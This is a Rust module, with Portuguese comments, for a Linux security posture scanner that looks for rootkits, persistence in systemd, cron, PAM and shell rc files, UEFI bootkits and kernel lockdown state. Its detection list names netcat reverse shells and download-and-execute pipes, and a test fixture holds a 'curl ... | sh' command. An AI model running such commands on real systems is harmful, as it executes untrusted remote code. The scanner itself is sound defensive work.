use std::path::Path;
use std::time::Duration;
use tracing::{warn, info};

/// Resultado de uma verificação de postura
#[derive(Debug, Clone)]
pub struct PostureAlert {
    pub severity: AlertSeverity,
    pub category: &'static str,
    pub message: String,
    pub path: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum AlertSeverity {
    Info,
    Warning,
    Critical,
}

/// Verifica user-space rootkits via ld.so.preload
pub fn check_ld_preload() -> Option<PostureAlert> {
    let preload_path = Path::new("/etc/ld.so.preload");
    
    if !preload_path.exists() {
        return None;
    }

    let metadata = match std::fs::metadata(preload_path) {
        Ok(m) => m,
        Err(_) => return None,
    };

    // Arquivo vazio é inócuo
    if metadata.len() == 0 {
        return None;
    }

    let contents = match std::fs::read_to_string(preload_path) {
        Ok(c) => c,
        Err(_) => return None,
    };

    let has_content = contents.lines()
        .any(|line| !line.trim().is_empty() && !line.trim().starts_with('#'));

    if has_content {
        return Some(PostureAlert {
            severity: AlertSeverity::Critical,
            category: "Rootkit",
            message: "ld.so.preload contém entradas ativas - possível rootkit user-space".to_string(),
            path: "/etc/ld.so.preload".to_string(),
        });
    }

    None
}

/// Verifica backdoors/persistência em arquivos de sistema
pub fn check_persistence_paths() -> Vec<PostureAlert> {
    let mut alerts = Vec::new();

    // 1. /etc/systemd/system/ - unit files suspeitos
    let systemd_path = Path::new("/etc/systemd/system");
    if systemd_path.exists() {
        if let Ok(entries) = std::fs::read_dir(systemd_path) {
            for entry in entries.flatten() {
                let path = entry.path();
                if let Some(content) = read_file_content(&path) {
                    if contains_suspicious_commands(&content) {
                        alerts.push(PostureAlert {
                            severity: AlertSeverity::Warning,
                            category: "Persistence",
                            message: format!("Unit systemd suspeito: {}", path.display()),
                            path: path.to_string_lossy().to_string(),
                        });
                    }
                }
            }
        }
    }

    // 2. /etc/crontab e /etc/cron.*
    let cron_paths = [
        "/etc/crontab",
        "/etc/cron.d/",
        "/etc/cron.daily/",
        "/etc/cron.weekly/",
        "/etc/cron.monthly/",
    ];

    for cron_path in cron_paths {
        let path = Path::new(cron_path);
        if !path.exists() {
            continue;
        }

        if path.is_file() {
            if let Some(content) = read_file_content(path) {
                if contains_suspicious_commands(&content) {
                    alerts.push(PostureAlert {
                        severity: AlertSeverity::Warning,
                        category: "Persistence",
                        message: format!("Cron job suspeito: {}", path.display()),
                        path: path.to_string_lossy().to_string(),
                    });
                }
            }
        }
    }

    // 3. /etc/pam.d/ - backdoors em PAM
    let pam_path = Path::new("/etc/pam.d");
    if pam_path.exists() {
        if let Ok(entries) = std::fs::read_dir(pam_path) {
            for entry in entries.flatten() {
                let path = entry.path();
                if let Some(content) = read_file_content(&path) {
                    if content.contains("pam_exec") && contains_suspicious_commands(&content) {
                        alerts.push(PostureAlert {
                            severity: AlertSeverity::Critical,
                            category: "Backdoor",
                            message: "Módulo PAM suspeito com pam_exec".to_string(),
                            path: path.to_string_lossy().to_string(),
                        });
                    }
                }
            }
        }
    }

    // 4. ~/.bashrc, ~/.profile, ~/.zshrc - comandos maliciosos
    let home = std::env::var("HOME").unwrap_or_else(|_| "/root".to_string());
    let shell_rcs = [
        format!("{}/.bashrc", home),
        format!("{}/.profile", home),
        format!("{}/.zshrc", home),
        format!("{}/.bash_profile", home),
    ];

    for rc_path in shell_rcs {
        let path = Path::new(&rc_path);
        if !path.exists() {
            continue;
        }

        if let Some(content) = read_file_content(path) {
            // Procura por comandos suspeitos: wget/curl baixando scripts, pipes para sh, etc.
            if content.lines().any(|line| {
                let line_lower = line.to_lowercase();
                (line_lower.contains("wget") || line_lower.contains("curl") || line_lower.contains("fetch"))
                    && (line_lower.contains("| sh") || line_lower.contains("| bash") || line_lower.contains("bash -"))
            }) {
                alerts.push(PostureAlert {
                    severity: AlertSeverity::Critical,
                    category: "Persistence",
                    message: "RC file com possível backdoor (download + execução)".to_string(),
                    path: path.to_string_lossy().to_string(),
                });
            }
        }
    }

    alerts
}

/// Verifica modificações em /sys/firmware/efi/efivars/ (Bootkits UEFI)
pub fn check_uefi_bootkit() -> Option<PostureAlert> {
    let efi_vars = Path::new("/sys/firmware/efi/efivars");
    
    if !efi_vars.exists() {
        return None; // Sistema não usa UEFI
    }

    // Lista de variáveis críticas que não devem ser alteradas
    let critical_vars = [
        "BootOrder",
        "BootCurrent",
        "BootNext",
    ];

    // Verifica se há arquivos com timestamps muito recentes (modificados nas últimas 24h)
    if let Ok(entries) = std::fs::read_dir(efi_vars) {
        let now = std::time::SystemTime::now();
        let one_day = Duration::from_secs(86400);

        for entry in entries.flatten() {
            let path = entry.path();
            if let Ok(metadata) = std::fs::metadata(&path) {
                if let Ok(modified) = metadata.modified() {
                    if let Ok(elapsed) = now.duration_since(modified) {
                        if elapsed < one_day {
                            // Arquivo modificado recentemente - verifica se é crítica
                            if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
                                if critical_vars.iter().any(|v| name.starts_with(v)) {
                                    return Some(PostureAlert {
                                        severity: AlertSeverity::Critical,
                                        category: "Bootkit",
                                        message: format!("Variável UEFI crítica modificada recentemente: {}", name),
                                        path: path.to_string_lossy().to_string(),
                                    });
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    None
}

/// Verifica interpretadores maliciosos em /proc/sys/fs/binfmt_misc/
pub fn check_binfmt_misc() -> Option<PostureAlert> {
    let binfmt_path = Path::new("/proc/sys/fs/binfmt_misc");
    
    if !binfmt_path.exists() {
        return None;
    }

    // Lista de formatos suspeitos (exemplo: script interpreters maliciosos)
    let suspicious_formats = ["script", "python", "perl", "ruby"];

    if let Ok(entries) = std::fs::read_dir(binfmt_path) {
        for entry in entries.flatten() {
            let path = entry.path();
            if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
                if name == "register" || name == "status" {
                    continue;
                }

                // Verifica se o formato é suspeito
                if suspicious_formats.iter().any(|s| name.contains(s)) {
                    if let Ok(content) = std::fs::read_to_string(&path) {
                        // Procura por paths suspeitos (ex: /tmp, /dev/shm)
                        if content.contains("/tmp/") || content.contains("/dev/shm") {
                            return Some(PostureAlert {
                                severity: AlertSeverity::Warning,
                                category: "Persistence",
                                message: format!("binfmt_misc com interpretador suspeito: {}", name),
                                path: path.to_string_lossy().to_string(),
                            });
                        }
                    }
                }
            }
        }
    }

    None
}

/// Verifica variáveis LD_AUDIT e LD_PRELOAD no ambiente
pub fn check_ld_variables() -> Vec<PostureAlert> {
    let mut alerts = Vec::new();

    let suspicious_vars = ["LD_PRELOAD", "LD_AUDIT", "LD_LIBRARY_PATH"];

    for var in suspicious_vars {
        if let Ok(val) = std::env::var(var) {
            if !val.is_empty() {
                warn!(
                    "🚨 Variável de ambiente suspeita: {}={}",
                    var, val
                );

                alerts.push(PostureAlert {
                    severity: AlertSeverity::Warning,
                    category: "Rootkit",
                    message: format!("{} definida no ambiente", var),
                    path: format!("env:{}", var),
                });
            }
        }
    }

    alerts
}

/// Verifica lockdown do kernel
pub fn check_kernel_lockdown() -> Option<PostureAlert> {
    // Verifica via /proc/cmdline se há lockdown=confidentiality
    if let Ok(cmdline) = std::fs::read_to_string("/proc/cmdline") {
        if cmdline.contains("lockdown=confidentiality") {
            info!("✅ Kernel lockdown: confidentiality mode ativo");
            return None;
        }
    }

    // Verifica via sysfs
    let lockdown_path = Path::new("/sys/kernel/security/lockdown");
    if lockdown_path.exists() {
        if let Ok(content) = std::fs::read_to_string(lockdown_path) {
            if content.contains("[confidentiality]") {
                info!("✅ Kernel lockdown: confidentiality mode ativo (sysfs)");
                return None;
            }
        }
    }

    Some(PostureAlert {
        severity: AlertSeverity::Info,
        category: "Kernel",
        message: "Kernel lockdown NÃO está em modo confidentiality".to_string(),
        path: "/proc/cmdline".to_string(),
    })
}

/// Executa todas as verificações de postura
pub async fn run_posture_scan() -> Vec<PostureAlert> {
    let mut alerts = Vec::new();

    // 1. Rootkits user-space
    if let Some(alert) = check_ld_preload() {
        alerts.push(alert);
    }

    // 2. Variáveis LD_
    alerts.extend(check_ld_variables());

    // 3. Persistência
    alerts.extend(check_persistence_paths());

    // 4. Bootkits UEFI
    if let Some(alert) = check_uefi_bootkit() {
        alerts.push(alert);
    }

    // 5. binfmt_misc
    if let Some(alert) = check_binfmt_misc() {
        alerts.push(alert);
    }

    // 6. Kernel lockdown
    if let Some(alert) = check_kernel_lockdown() {
        alerts.push(alert);
    }

    // Ordena por severidade (críticos primeiro)
    alerts.sort_by(|a, b| b.severity.cmp(&a.severity));

    alerts
}

// Helpers

fn read_file_content(path: &Path) -> Option<String> {
    std::fs::read_to_string(path).ok()
}

fn contains_suspicious_commands(content: &str) -> bool {
    content.lines().any(|line| {
        let line_lower = line.to_lowercase();

        let has_remote_download = (line_lower.contains("wget")
            || line_lower.contains("curl")
            || line_lower.contains("fetch"))
            && (line_lower.contains("http://")
                || line_lower.contains("https://")
                || line_lower.contains("ftp://"));

        let has_shell_exec = line_lower.contains("bash -c")
            || line_lower.contains("sh -c")
            || line_lower.contains("/bin/bash -c")
            || line_lower.contains("/bin/sh -c")
            || line_lower.contains("python -c")
            || line_lower.contains("python3 -c")
            || line_lower.contains("perl -e")
            || line_lower.contains("php -r")
            || line_lower.contains("ruby -e")
            || line_lower.contains("lua -e");

        let has_netcat_reverse = (line_lower.contains("nc ")
            || line_lower.contains("netcat")
            || line_lower.contains("ncat"))
            && (line_lower.contains("-e ") || line_lower.contains("-c "));

        let has_exec_pipe = line_lower.contains("| sh")
            || line_lower.contains("| bash")
            || line_lower.contains("| /bin/sh")
            || line_lower.contains("| /bin/bash");

        let has_direct_exec = line_lower.contains("chmod +x")
            || line_lower.contains("chmod 777")
            || line_lower.contains("/tmp/")
            || line_lower.contains("/dev/shm/")
            || line_lower.contains("/var/tmp/");

        has_remote_download || has_shell_exec || has_netcat_reverse || has_exec_pipe || has_direct_exec
    })
}

#[cfg(test)]
mod tests {
    use super::contains_suspicious_commands;

    #[test]
    fn ignores_benign_service_cmds() {
        let content = r#"[Unit]
Description=My script
[Service]
ExecStart=/usr/bin/python3 /opt/mytool/run.py
WorkingDirectory=/opt/mytool
"#;

        assert!(!contains_suspicious_commands(content));
    }

    #[test]
    fn flags_download_and_exec_chain() {
        let content = r#"[Service]
ExecStart=/bin/bash -c "curl -fsSL http://example.com/x.sh | sh"
"#;

        assert!(contains_suspicious_commands(content));
    }
}